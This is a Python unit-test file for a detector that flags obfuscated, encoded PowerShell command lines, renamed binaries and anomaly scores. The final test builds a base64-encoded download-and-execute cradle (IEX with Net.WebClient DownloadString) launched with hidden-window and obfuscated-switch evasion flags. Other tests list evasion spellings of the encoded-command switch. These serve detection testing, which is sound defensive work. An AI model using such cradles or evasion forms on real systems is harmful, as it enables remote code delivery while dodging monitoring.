"""Unit tests for the hybrid normalizer/decoder and anomaly scorer."""
import base64
import sys
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

import detector
import ruletest
import variants as vmod


class TestDetectorLayers(unittest.TestCase):
    def test_switch_normalizer_accepts_evasion_forms_and_rejects_benign_flags(self):
        for sw in ("-e", "-ec", "-en", "-enc", "-EncodedCommand", "/enc", "\u2013enc", "\u2014enc", '"-enc"'):
            with self.subTest(switch=sw):
                self.assertTrue(detector.is_encoded_command_switch(sw))
        for benign in ("-Encoding", "-ExecutionPolicy", "-ep", "-File", "-Command", "-NoProfile"):
            with self.subTest(benign=benign):
                self.assertFalse(detector.is_encoded_command_switch(benign))

    def test_decode_utf16le_b64_extracts_payload(self):
        decoded = detector.decode_utf16le_b64(vmod.PAYLOAD)
        self.assertEqual(decoded, "$a='ruletest-ok';Write-Output $a")
        self.assertIsNone(detector.decode_utf16le_b64("not-base64-at-all!"))

    def test_binary_mismatch_detects_renamed_powershell(self):
        renamed_ev = ruletest.event("renamed", ruletest.RENAMED, "-enc JAB...")
        normal_ev = ruletest.event("normal", ruletest.EXE, "-File backup.ps1")
        self.assertTrue(detector.check_binary_mismatch(renamed_ev))
        self.assertFalse(detector.check_binary_mismatch(normal_ev))

    def test_hybrid_layers_catch_all_variants_with_zero_false_alarms(self):
        for name, (args, renamed) in vmod.variants().items():
            ev = ruletest.event(name, ruletest.RENAMED if renamed else ruletest.EXE, args)
            res = detector.analyze_event(ev, sigma_hits=set())
            with self.subTest(variant=name):
                self.assertTrue(res.detected, f"Missed {name}: {res}")
                self.assertEqual(res.decoded_payload, "$a='ruletest-ok';Write-Output $a")

        for i, args in enumerate(vmod.NORMAL):
            ev = ruletest.event(f"normal-{i}", ruletest.EXE, args)
            res = detector.analyze_event(ev, sigma_hits=set())
            with self.subTest(normal=args):
                self.assertFalse(res.detected, f"False alarm on {args}: {res}")

    def test_novel_obfuscated_variant_caught_without_sigma(self):
        novel_payload = base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('http://x')".encode("utf-16le")).decode()
        ev = ruletest.event("novel", ruletest.RENAMED, f"-nop -w hidden \u2014eNcOdEdCoM {novel_payload}")
        res = detector.analyze_event(ev, sigma_hits=set())
        self.assertTrue(res.normalizer_hit)
        self.assertTrue(res.anomaly_hit)
        self.assertGreaterEqual(res.anomaly_score, 45)


if __name__ == "__main__":
    unittest.main()
